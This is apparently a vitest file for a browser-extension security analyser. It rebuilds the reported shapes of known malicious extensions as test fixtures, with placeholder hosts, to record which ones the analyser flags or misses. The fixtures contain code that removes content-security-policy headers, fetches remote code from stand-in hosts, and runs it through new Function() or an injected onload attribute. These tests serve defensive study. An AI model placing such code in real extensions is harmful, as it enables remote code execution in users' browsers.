// Known attacks, rebuilt as harmless packages: the reported shape only, with servers that do not exist. Each test
// states what a first check shows today, misses included. Sources are in the research report.

import { describe, expect, it } from 'vitest';
import { zip } from './__fixtures__/build';
import { analyse } from './analyse';
import type { Report } from './types';

async function check(manifest: object, files: Record<string, string>): Promise<Report> {
  const bytes = zip({ 'manifest.json': JSON.stringify({ manifest_version: 3, name: 'T', version: '1', ...manifest }), ...files });
  return analyse({ bytes, store: null, id: null, libraries: [], badList: { byId: new Map(), bySha256: new Map() }, listing: { status: 'none' } });
}

const everywhere = [{ matches: ['<all_urls>'], js: ['content.js'] }];

describe('known attacks', () => {
  it('QuickLens, 2026: caught, for removing the headers that would block its payload', async () => {
    const r = await check(
      { permissions: ['declarativeNetRequest', 'storage'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' }, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } },
      {
        'rules.json': '[{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[{"header":"content-security-policy","operation":"remove"}]},"condition":{"resourceTypes":["main_frame"]}}]',
        'bg.js': 'setInterval(async () => { const r = await fetch("https://config.example/v1"); chrome.storage.local.set(await r.json()); }, 300000);',
        'content.js': 'chrome.storage.local.get("code", ({ code }) => { const i = document.createElement("img"); i.setAttribute("onload", code); });',
      },
    );
    expect(r.hardFails.map((f) => f.rule)).toEqual(['strips-headers']);
  });

  it('ShadyPanda, 2024: flagged Medium, for running code it fetched', async () => {
    const r = await check(
      { permissions: ['alarms'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'bg.js' } },
      {
        'bg.js': 'chrome.alarms.create("c", { periodInMinutes: 60 }); chrome.alarms.onAlarm.addListener(async () => { const r = await fetch("https://api.example/task"); chrome.storage.local.set({ task: await r.text() }); });',
        'content.js': 'chrome.storage.local.get("task", ({ task }) => new Function(task)());',
      },
    );
    expect(r.hardFails).toEqual([]);
    expect(r.axes.code).toMatchObject({ tier: 'medium', points: 15 });
  });

  it('Cyberhaven, 2024: missed on a first check, which sees only its wide reach', async () => {
    const r = await check(
      { permissions: ['cookies', 'storage', 'tabs', 'scripting'], host_permissions: ['<all_urls>'], content_scripts: everywhere, background: { service_worker: 'worker.js' } },
      {
        'worker.js': 'fetch("https://config.example/ai").then((r) => r.json()).then((c) => chrome.storage.local.set({ c }));',
        'content.js': 'chrome.storage.local.get("c", ({ c }) => { if (c && location.host === c.site) chrome.runtime.sendMessage({ kind: "seen" }); });',
      },
    );
    expect(r.hardFails).toEqual([]);
    expect(r.axes.code.tier).toBe('low');
    expect(r.axes.reach.share).toBeGreaterThan(50);
  });
});
